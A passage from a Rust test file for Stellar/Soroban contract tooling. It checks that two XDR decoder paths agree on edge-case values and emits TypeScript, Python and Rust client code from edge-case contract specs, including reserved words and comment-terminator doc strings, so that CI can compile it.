    let mut cases: Vec<ScVal> = Vec::new();

    // Error variant.
    cases.push(ScVal::Error(ScError::Contract(7)));
    cases.push(ScVal::Error(ScError::WasmVm(ScErrorCode::InvalidAction)));
    cases.push(ScVal::Error(ScError::Context(ScErrorCode::MissingValue)));
    cases.push(ScVal::Error(ScError::Storage(ScErrorCode::ExceededLimit)));
    cases.push(ScVal::Error(ScError::Object(ScErrorCode::UnexpectedType)));
    cases.push(ScVal::Error(ScError::Value(ScErrorCode::InvalidInput)));
    cases.push(ScVal::Error(ScError::Auth(ScErrorCode::InvalidAction)));
    cases.push(ScVal::Error(ScError::Budget(ScErrorCode::ExceededLimit)));

    // Invalid UTF-8 string.
    cases.push(ScVal::String(ScString(
        vec![0xff, 0xfe, 0x00, 0x41].try_into().unwrap(),
    )));

    // LedgerKeyNonce.
    cases.push(ScVal::LedgerKeyNonce(ScNonceKey { nonce: 42 }));

    // ContractInstance.
    cases.push(ScVal::ContractInstance(ScContractInstance {
        executable: stellar_xdr::curr::ContractExecutable::Wasm(Hash([7u8; 32])),
        storage: None,
    }));

    // I256 / U256.
    cases.push(ScVal::I256(stellar_xdr::curr::Int256Parts {
        hi_hi: 0,
        hi_lo: 0,
        lo_hi: 0,
        lo_lo: 1234,
    }));
    cases.push(ScVal::U256(UInt256Parts {
        hi_hi: 0,
        hi_lo: 0,
        lo_hi: 0,
        lo_lo: 1234,
    }));

    // A few primitives for good measure.
    cases.push(ScVal::Bool(true));
    cases.push(ScVal::Void);
    cases.push(ScVal::U32(7));
    cases.push(ScVal::I128(stellar_xdr::curr::Int128Parts {
        hi: 0,
        lo: 300,
    }));
    cases.push(ScVal::Symbol(XSymbol("fee".try_into().unwrap())));
    cases.push(ScVal::Bytes(ScBytes(vec![0xde, 0xad].try_into().unwrap())));
    cases.push(ScVal::Address(ScAddress::Account(AccountId(
        PublicKey::PublicKeyTypeEd25519(stellar_xdr::curr::Uint256([3u8; 32])),
    ))));

    // Silence unused import warnings for types only used in comments.

    for v in cases {
        let bytes = v.to_xdr(Limits::none()).unwrap();
        let b64 = base64_encode(&bytes);
        let typed = decode_scval(&v);
        let byte = decode_scval_base64(&b64);
        assert_eq!(typed, byte, "decoder paths disagree for {v:?} (b64={b64})");
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// 9. COMPILE-READY CODEGEN CORPUS (#882)
// ═══════════════════════════════════════════════════════════════════════════

/// Build a spec exercising adversarial codegen inputs: reserved-word names,
/// duplicate normalised names, very long doc strings, nested option/result
/// types and a 100-field struct.
fn adversarial_codegen_spec() -> ContractSpec {
    let mut entries: Vec<ScSpecEntry> = Vec::new();

    // Reserved words as function / input names across all three targets.
    for (i, reserved) in ["type", "class", "fn", "self", "match", "def"].iter().enumerate() {
        entries.push(ScSpecEntry::FunctionV0(ScSpecFunctionV0 {
            doc: "".try_into().unwrap(),
            name: sym(reserved),
            inputs: vec![ScSpecFunctionInputV0 {
                doc: "".try_into().unwrap(),
                name: (*reserved).try_into().unwrap(),
                type_: ScSpecTypeDef::I128,
            }]
            .try_into()
            .unwrap(),
            outputs: vec![ScSpecTypeDef::Void].try_into().unwrap(),
        }));
        let _ = i;
    }

    // Duplicate normalised names: `foo-bar`, `foo_bar`, `FooBar` all collapse.
    for raw in ["foo-bar", "foo_bar", "FooBar", "foo bar"] {
        entries.push(ScSpecEntry::FunctionV0(ScSpecFunctionV0 {
            doc: "".try_into().unwrap(),
            name: sym(raw),
            inputs: vec![].try_into().unwrap(),
            outputs: vec![ScSpecTypeDef::Void].try_into().unwrap(),
        }));
    }

    // Very long doc strings (multi-kilobyte, with newlines and quotes).
    let long_doc = format!(
        "{}\n\"quoted\" \\ backslash\n{}",
        "A very long documentation line. ".repeat(200),
        "*/ \"\"\" end".repeat(20)
    );
    entries.push(ScSpecEntry::FunctionV0(ScSpecFunctionV0 {
        doc: long_doc.as_str().try_into().unwrap(),
        name: sym("long_doc_fn"),
        inputs: vec![].try_into().unwrap(),
        outputs: vec![ScSpecTypeDef::Void].try_into().unwrap(),
    }));

    // Nested option / result types.
    let nested = ScSpecTypeDef::Option(Box::new(ScSpecTypeDef::Result(Box::new(
        ScSpecTypeDef::Option(Box::new(ScSpecTypeDef::I128)),
    ))));
    entries.push(ScSpecEntry::FunctionV0(ScSpecFunctionV0 {
        doc: "".try_into().unwrap(),
        name: sym("nested_option_result"),
        inputs: vec![ScSpecFunctionInputV0 {
            doc: "".try_into().unwrap(),
            name: "value".try_into().unwrap(),
            type_: nested.clone(),
        }]
        .try_into()
        .unwrap(),
        outputs: vec![nested].try_into().unwrap(),
    }));

    // A 100-field struct.
    let fields: Vec<ScSpecUdtStructFieldV0> = (0..100)
        .map(|i| ScSpecUdtStructFieldV0 {
            doc: "".try_into().unwrap(),
            name: format!("field_{i}").try_into().unwrap(),
            type_: if i % 2 == 0 {
                ScSpecTypeDef::I128
            } else {
                ScSpecTypeDef::Address
            },
        })
        .collect();
    entries.push(ScSpecEntry::UdtStructV0(ScSpecUdtStructV0 {
        doc: "".try_into().unwrap(),
        lib: "".try_into().unwrap(),
        name: "BigStruct".try_into().unwrap(),
        fields: fields.try_into().unwrap(),
    }));

    ContractSpec::from_spec_xdr_simple(&spec_bytes(&entries))
        .expect("adversarial codegen spec must parse")
}

/// Emit generated TypeScript, Python and Rust clients for the golden corpus
/// plus adversarial interfaces into a temp directory so CI can compile them.
///
/// Set `LUMENQRAPH_CODEGEN_OUT=<dir>` to write the sources to a stable
/// location (used by the CI codegen-compile job). Without it, the sources are
/// written to a unique directory under the system temp dir and the path is
/// printed so it can be inspected.
#[test]
fn codegen_emit_compile_corpus() {
    let specs: Vec<(&str, ContractSpec)> = vec![
        ("sep41", sep41_spec()),
        ("udt", udt_spec()),
        ("hostile", hostile_spec()),
        ("adversarial", adversarial_codegen_spec()),
    ];

    let out_dir = match std::env::var_os("LUMENQRAPH_CODEGEN_OUT") {
        Some(dir) => std::path::PathBuf::from(dir),
        None => std::env::temp_dir().join(format!(
            "lumenqraph-codegen-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        )),
    };
    std::fs::create_dir_all(&out_dir).expect("create codegen output dir");

    for (name, spec) in &specs {
        let ts = lumenqraph_core::codegen::typescript_client("CTEST", spec);
        let py = lumenqraph_core::codegen::python_client("CTEST", spec);
        let rs = lumenqraph_core::codegen::rust_client("CTEST", spec);

        // Sanity: every target must produce non-empty output.
        assert!(!ts.trim().is_empty(), "{name}: empty TypeScript output");
        assert!(!py.trim().is_empty(), "{name}: empty Python output");
        assert!(!rs.trim().is_empty(), "{name}: empty Rust output");

        std::fs::write(out_dir.join(format!("{name}.ts")), ts).expect("write ts");
        std::fs::write(out_dir.join(format!("{name}.py")), py).expect("write py");
        std::fs::write(out_dir.join(format!("{name}.rs")), rs).expect("write rs");
    }

    eprintln!("codegen corpus written to {}", out_dir.display());
}

/// Minimal base64 encoder so the test does not depend on a crate feature.
fn base64_encode(input: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(ALPHABET[((n >> 18) & 0x3f) as usize] as char);
        out.push(ALPHABET[((n >> 12) & 0x3f) as usize] as char);
        if chunk.len() > 1 {
            out.push(ALPHABET[((n >> 6) & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(ALPHABET[(n & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}
